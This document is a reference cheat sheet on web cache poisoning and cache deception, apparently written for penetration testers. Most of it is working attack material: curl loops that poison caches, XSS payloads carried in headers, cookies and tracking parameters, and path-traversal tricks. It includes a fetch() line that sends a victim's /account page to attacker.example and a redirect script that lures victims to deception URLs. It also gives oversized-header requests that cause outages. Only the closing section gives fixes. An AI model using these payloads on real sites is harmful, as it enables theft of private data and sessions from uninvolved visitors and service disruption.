---
title: Web cache poisoning and deception — Reference
brand: Web<span>Cache</span>
tagline: Web cache reference · poisoning and deception
sub: A cache keeps the answer it gave one visitor and gives it to the rest. Either I get something of mine into that answer, or I get somebody's private answer kept where I can ask for it
---
A practical reference for testing sites that sit behind a cache: a reverse proxy, a CDN, or
a cache inside the application. Use only on systems you are authorized to test.

# Workflow

```
1. Is there a cache? The same address twice: Age, X-Cache, or a second answer identical to the first, down to the time printed on it.
2. Work on an address of my own: ?cb=<a number>. First check that the query is part of the key, or the number protects nobody.
3. What is in the key? Keep a copy, change one thing, ask again. HIT: that thing does not count.
4. What changes the answer and does not count? Headers, cookies, parameters, the path as written. That is the way in.
5. Where does it land? The address of a script, an attribute, a script block, a Location, the status.
6. A private page, and somebody who opens links? Deception needs nothing reflected at all.
7. Attack first, check second, repeat. The first request after a copy expires becomes the copy, a check included.
8. Then the real address, without the number, timed to the visit.
```

# Is there a cache? {#detect}

```
curl -s -o /dev/null -D- 'https://target.example/?cb=1' | grep -iE '^(age|via|vary|x-cache|x-varnish|cf-cache|cache-)'
curl -s -o /dev/null -D- 'https://target.example/?cb=1' | grep -iE '^(age|via|vary|x-cache|x-varnish|cf-cache|cache-)'
# no header says anything: the same number gives the same page, another number gives another
for n in 1 1 2; do curl -s "https://target.example/?cb=$n" | md5sum; done
```

| Header | A copy | Printed for me |
|---|---|---|
| `Age` | Greater than 0 | 0, or missing |
| `X-Cache`, `X-Cache-Status` | `HIT`, `STALE`, `UPDATING` | `MISS`, `EXPIRED`, `BYPASS` |
| `CF-Cache-Status` | `HIT` | `MISS`, `EXPIRED`. `DYNAMIC`: that address is not cached at all |
| `X-Varnish` | Two numbers | One number |
| `Cache-Status` | `…; hit` | `…; fwd=miss` |
| `Cache-Control: public, max-age=30` | Kept for 30 seconds | |
| `Cache-Control: private`, `no-store` | Should not be kept. Check: some rules ignore it | |

nginx says nothing unless its administrator added a header. There the only sign is a page
that comes back identical: the same time, the same token, the same counter.

Look everywhere, not only at the front page: its scripts and styles, a page that does not
exist, `/robots.txt`. Always `MISS`? Ask without cookies, and ask for a `.js`.

# What is in the key {#key}

The key is what the cache compares to decide that two requests are the same: usually the
host, the path and the query. Anything that changes the answer and is not in the key is a
way in.

```
k=$RANDOM
curl -s -o /dev/null "https://target.example/?cb=$k"                         # keep a copy
curl -s -o /dev/null -D- "https://target.example/?cb=$k&zqx=1"      | grep -i x-cache    # another parameter
curl -s -o /dev/null -D- "https://target.example/?cb=$k" -H 'Cookie: zqx=1'   | grep -i x-cache
curl -s -o /dev/null -D- "https://target.example/?cb=$k" -A zqx                 | grep -i x-cache
curl -s -o /dev/null -D- "https://target.example/?cb=$k" -H 'X-Forwarded-Host: zqx.example' | grep -i x-cache
curl -s -o /dev/null -D- --path-as-is "https://target.example//?cb=$k"          | grep -i x-cache
```

| Usually in the key | Usually not |
|---|---|
| Host, path, the whole query and its order | `X-Forwarded-*`, `User-Agent`, `Origin`, cookies |
| Whatever the answer names in `Vary` | `Authorization`, the body of a `GET` |

How caches differ, as they come:

- **nginx** keeps nothing without a rule. With one, cookies neither stop a copy nor count. It cannot be told to refresh: wait for the copy to expire.
- **Varnish** does not use the cache at all for a request with a cookie or `Authorization`, unless its VCL removes them.
- **Apache, Squid, HAProxy** obey a `Cache-Control: no-cache` in my request and replace the copy at once.
- **CDNs** mostly keep by file extension and leave HTML alone.

When the query is not in the key, `?cb=` protects nobody. Put the number somewhere that does
count: a path segment the application ignores, or a header named in `Vary`.

# A private answer that is already kept {#stored}

Before attacking anything, ask for what is private with no session at all, more than once.

```
for p in /account /profile /api/me /admin /dashboard /proofs /staff; do curl -s -o /dev/null -w "%{http_code} $p\n" "https://target.example$p"; done
```

A `302` now and a `200` a few seconds later is a cache handing out the copy made for whoever
asked last. It happens when the key has no session in it and the cache was told to ignore
what the application says: `proxy_ignore_headers Cache-Control`, `CacheStorePrivate On`, a
VCL that removes cookies. A kept `Set-Cookie` is the same mistake, and gives the next visitor
somebody's session.

# Poisoning: a header {#headers}

```
for h in X-Forwarded-Host X-Host X-Forwarded-Server X-Original-Host X-Forwarded-For X-Real-IP X-Forwarded-Port X-Forwarded-Prefix X-Forwarded-Proto X-Original-URL X-Rewrite-URL Referer Origin Accept-Language; do
  k=$RANDOM; curl -s -o /dev/null "https://target.example/?cb=$k" -H "$h: zqx.example"
  curl -s "https://target.example/?cb=$k" | grep -q zqx && echo "$h is kept"
done
```

The first request sends the header, the second does not. If `zqx` is in the second answer,
the header changes the page and the cache hands the change to everybody.

| It lands in | Do |
|---|---|
| `<script src="//zqx.example/app.js">` | Serve that file myself, same path, `Content-Type: text/javascript` |
| An attribute: `canonical`, `og:url`, `href`, `action` | `X-Forwarded-Host: x"><script src=//attacker.example/x.js></script>` |
| A string in a script | `x"-alert(1)-"`, or `</script><script>…` when quotes are escaped |
| The address of a JSON the page fetches | Serve the JSON, with `Access-Control-Allow-Origin: *` |
| `Location:` | A kept redirect, below |

```
# attack, then check, then wait. Never the check first
until curl -s -o /dev/null https://target.example/ -H 'X-Forwarded-Host: attacker.example'; curl -s https://target.example/ | grep -q attacker.example; do sleep 2; done
```

My script runs on the target's origin, in the browser of whoever is handed the copy. It reads
what that visitor can read, `HttpOnly` cookie or not:

```
fetch('/account').then(r => r.text()).then(t => navigator.sendBeacon('https://attacker.example/c', t))
```

# Poisoning: a cookie {#cookies}

Cookies the site sets itself (`lang`, `theme`, `currency`, `edition`) are often written into
the page, and are almost never in the key.

```
Cookie: lang=</script><script>alert(1)</script>       inside a script block: works even when quotes are escaped
Cookie: lang=x<svg/onload=alert(1)>                   in the text of the page
Cookie: lang=x"-alert(1)-"                            in a script string
Cookie: lang=x%22-alert(1)-%22                        the same, where the application decodes %XX (PHP, Express)
```

A `;` ends a cookie and a space is not allowed: send them as `%3B` and `%20` where the
application decodes, or write the code without them (backticks, commas).

# Poisoning: a parameter the cache leaves out {#params}

Tracking parameters are removed from the key so that every newsletter link does not make a
copy of its own. If the page prints the address it was asked for, they are a way in.

```
for p in utm_source utm_medium utm_campaign utm_content utm_term gclid fbclid ref lang callback _; do
  k=$RANDOM; curl -s -o /dev/null "https://target.example/?cb=$k&$p=zqx$k"
  curl -s "https://target.example/?cb=$k" | grep -q "zqx$k" && echo "$p is not in the key"
done
# a browser would encode the quote. curl does not, and the copy is kept as it was printed
curl -s -o /dev/null 'https://target.example/?utm_content="><script>alert(1)</script>'
```

Same copy for `?cb=1` and `?cb=2`: no parameter counts at all, and any of them will do.

# Cloaking a parameter {#cloaking}

The cache looks at one parameter (`callback`, `id`) and that is the one to change. Hide the
second value where the cache does not look and the application does.

```
/js/geo.js?callback=show&callback=alert(1)//             sent twice
/js/geo.js?callback=show&utm_content=x;callback=alert(1)//      behind a ; (the utm parameter is not in the key)
GET /js/geo.js?callback=show   with a body:  callback=alert(1)//      a "fat GET"
GET /js/geo.js?callback=show   with X-HTTP-Method-Override: POST and that body
```

| Sent twice, the application uses | |
|---|---|
| The last | PHP, Django, Rails, Tornado |
| The first | Flask, Go, Node's `URLSearchParams` |

nginx's `$arg_name` is the first. With `$arg_callback` in the key and PHP behind it, the copy
kept for the first value is written with the second. A `;` only separates parameters in old
stacks (Python before 3.9.2, Go before 1.17, Rack 2). A body on a `GET` is passed on by most
caches and read by the frameworks that merge every source of parameters into one.

For JSONP the code has to end in something callable: `alert(1);show` keeps the page working.

# The path: as written, and tidied up {#path}

```
curl -s --path-as-is 'https://target.example/zqx<b>1' | grep -c 'zqx<b>1'
```

A missing page that prints its address as written is no XSS in a browser, which sends `%3C`.
With a cache that keys on the tidy path it is: the copy printed for my raw request is handed
to the browser that asks with `%3C`.

```
curl -s -o /dev/null --path-as-is 'https://target.example/zqx<script>alert(1)</script>'
curl -s 'https://target.example/zqx%3Cscript%3Ealert(1)%3C/script%3E' | grep -c '<script>alert(1)'
```

Tidying also resolves `/../`, so a raw address can carry a payload and still be the key of a
page people really open:

```
/<script/src=//attacker.example/x.js></script>/../../../../../archive/1998       ->  key: /archive/1998
```

Every slash in the payload opens a folder that has to be closed with one more `/..`. A
doubled slash counts once. No spaces, no `?`.

| nginx `proxy_cache_key` | Tidy path | Query |
|---|---|---|
| default, or with `$request_uri` | No: the address as written | In the key |
| `$uri$is_args$args` | Yes | In the key, as written |
| `$uri` alone | Yes | Not in the key at all |
| `$uri$arg_id` | Yes | Only the first `id` |

# A redirect that is kept {#redirects}

```
curl -s -o /dev/null -D- 'https://target.example/?cb=1' -H 'X-Forwarded-Proto: http' | grep -i '^location'
curl -s -o /dev/null -D- 'https://target.example/?cb=2' -H 'X-Forwarded-Scheme: http' -H 'X-Forwarded-Host: zqx.example' | grep -i '^location'
```

One header makes the application redirect, a second one says where to. Poison the script,
not the page: the page stays as it was, and its `<script src>` follows the redirect to my
server. If the redirect goes to `https://` on my host I need a certificate there. If it only
swaps the scheme, the page redirects to itself: that is an outage, not a theft.

# An error that is kept {#errors}

The cache lets something through that the application refuses, and keeps the refusal. For a
report, show it on an address with `?cb=` only: on the real one it is an outage.

```
-H 'X-HTTP-Method-Override: DELETE'                  another method: 404 or 405
-H "X-A: $(printf 'A%.0s' $(seq 9000))"              a header longer than the server behind accepts: 400 or 431
-H "$(printf 'X-A: a\001b')"                         a byte that is not allowed: 400
-H 'X-Forwarded-Proto: http'                         a redirect to itself
-H 'Range: bytes=zqx'   -H 'Authorization: Basic enF4'
```

It works where the cache is more tolerant than what is behind it, and where errors are kept:
`proxy_cache_valid any`, or an error page sent with `Cache-Control: public`.

# Vary: one copy per kind of visitor {#vary}

| The answer says | The copy I poison reaches |
|---|---|
| `Vary: User-Agent` | Browsers that send exactly the `User-Agent` I sent |
| `Vary: Accept-Encoding` | The same `Accept-Encoding`. Browsers send `gzip, deflate` over http and `gzip, deflate, br, zstd` over https. curl sends none |
| `Vary: Cookie` | Visitors with the same cookies: in practice, visitors with none |
| `Vary: Origin` | Requests made by script from that origin |

To learn somebody's `User-Agent`, have their browser load something of mine: a picture in a
comment, a profile, a letter. Then:

```
curl -s -o /dev/null https://target.example/ -A "$THEIRS" -H 'X-Forwarded-Host: attacker.example'
```

A poison that I can see with curl and the victim never gets is usually this.

# Deception: somebody's private page, kept {#deception}

Nothing is reflected. A private page (`/account`, `/profile`, `/api/me`) is asked for under an
address the cache takes for a file. Test it with my own account first:

```
curl -s -b "$MINE" 'https://target.example/account/zqx1.css' | grep -c "$MY_NAME"      # 1: the application still serves the page
curl -s            'https://target.example/account/zqx1.css' | grep -c "$MY_NAME"      # 1: and anybody can read the copy
```

Then the victim opens an address with a name nobody has used, and I read it right after:

```
<script>location = 'https://target.example/account/zqx9001.css'</script>
```

- I never open that address first: the copy would be mine.
- They have to navigate there. An `<img>` from another site does not carry a `Lax` cookie.
- `Vary: Cookie` on the page: the copy only answers to their cookie. Look for another page.
- What to read: an API key, a CSRF token, an email address, an id for the next step.

# Which address, for which rule {#traversal}

| The cache keeps what | Address |
|---|---|
| Ends like a file, looking at the whole URL | `/account?x.css` |
| Ends like a file, looking at the path | `/account/x.css` · `/account;x.css` (Java) · `/account.css` (Rails) |
| Is under `/static/`, after tidying the path | `/account/..%2fstatic/x`, where the application serves the page under any longer path |
| Is under `/static/`, on the path as written | `/static/..%2faccount`, where something behind decodes the slash |
| Is one of a few files (`/robots.txt`) | `/account;%2f..%2frobots.txt` (Java) |

`%2f` is a slash for a server that decodes before it decides and three characters for one
that does not. That difference is the whole attack: one side sees a private page, the other
a file. A rule that says "never keep anything under `/admin/`" is decided the same way, and
is left the same way.

A browser resolves `../` before sending, so those never arrive. It leaves `..%2f`, `..;/`,
`%0a` and `//` alone. With curl everything goes, with `--path-as-is`.

```
# which character cuts the path short, for this application?
for d in ';' '!' ',' ':' '%00' '%0a' '%23' '%2f' '%3b' '%3f'; do printf '%-5s ' "$d"; curl -s -b "$MINE" "https://target.example/account${d}x" | grep -c "$MY_NAME"; done
```

# When the session is not a cookie {#token}

An API that wants a token in a header cannot be reached by a link: the browser does not add
the header. The application's own script does. If it builds an address from something in
the page's address, I choose which address it asks for, with the victim's token:

```
the page does      fetch('/api/issues/' + issue, { headers: { 'X-Auth-Token': token } })     issue comes from ?issue=
I send             https://target.example/read?issue=../me/zqx9003.css
their browser asks /api/me/zqx9003.css      with their token
I read             curl -s https://target.example/api/me/zqx9003.css
```

Two relatives of the same idea:

- **An XSS that only I can see** (my own profile). Keep my page with a deception address and
  send that address: it now runs in their browser, on the site, with their session.
- **HTML but no script** in a place they will look at: `<img src="/account/zqx9002.css">`.
  A request from the site itself always carries the cookie, and the copy is there for me.

# A cache inside the application {#internal}

No header at all, and the second answer is the first. Decorators and middleware
(`@cache.cached()`, `cache_page()`, `apicache`) often key on the path alone: not the query,
not the cookie, sometimes not even the method.

```
for n in 1 1 2; do curl -s "https://target.example/search?q=$n" | md5sum; done       # three equal: the query does not count
curl -s -b "$MINE" https://target.example/account >/dev/null; curl -s https://target.example/account | grep -c "$MY_NAME"
```

# With the configuration in hand {#config}

```
grep -rnE 'proxy_cache|proxy_ignore|vcl_hash|hash_data|req\.url ?~|beresp\.ttl|CacheEnable|CacheIgnore|CacheStore|@cache|cache_page|apicache' .
```

| It says | It allows |
|---|---|
| nginx `proxy_cache` and no `proxy_cache_key` | The default key has no `Host` in it: the header is one more way in |
| `proxy_cache_key` with `$uri` | Raw and tidy paths share a copy |
| `proxy_cache_key` with no `$args` or `$request_uri` | No parameter counts |
| `proxy_cache_key` with `$arg_id` | `?id=1&id=2` |
| `proxy_ignore_headers Cache-Control Set-Cookie` | Private pages and pages that set cookies are kept |
| `proxy_ignore_headers Vary` | One copy for everybody, whatever the page says |
| `proxy_cache_valid any …`, or `404`, `301` | Errors and redirects are kept |
| `location ~* \.css$` with a cache | Deception by ending, on the path |
| `location /static/` with a cache | Deception by folder, through `..%2f` |
| VCL `if (req.url ~ "\.css$")` | Deception by ending, on the whole URL: `?x.css` |
| VCL `unset req.http.Cookie` | Answers to signed-in visitors are kept too |
| Apache `CacheStorePrivate On`, `CacheStoreNoStore On`, `CacheIgnoreQueryString On` | Private answers are kept; no parameter counts |

# Fixes

```
# the key holds everything that changes the answer, or the cache removes it before the application sees it
proxy_set_header X-Forwarded-Host "";
proxy_cache_key "$scheme$host$request_uri";
# the application decides what is private, and the cache obeys
add_header Cache-Control "private, no-store";            # on every page about one visitor
# no proxy_ignore_headers Cache-Control, no proxy_cache_valid any
```

- Do not build pages, links or redirects from `X-Forwarded-*` unless the proxy in front sets
  them and removes the visitor's own.
- Keep by folder, never by ending, and decide on the same form of the path the application
  will see. An address the application does not know is a 404: `/account/x.css` is not `/account`.
- Do not keep errors, redirects or anything with `Set-Cookie`.
- The same limits for headers, methods and characters in the cache and behind it.
- Escape what is printed, the address of the page included. The cache only spreads the bug.
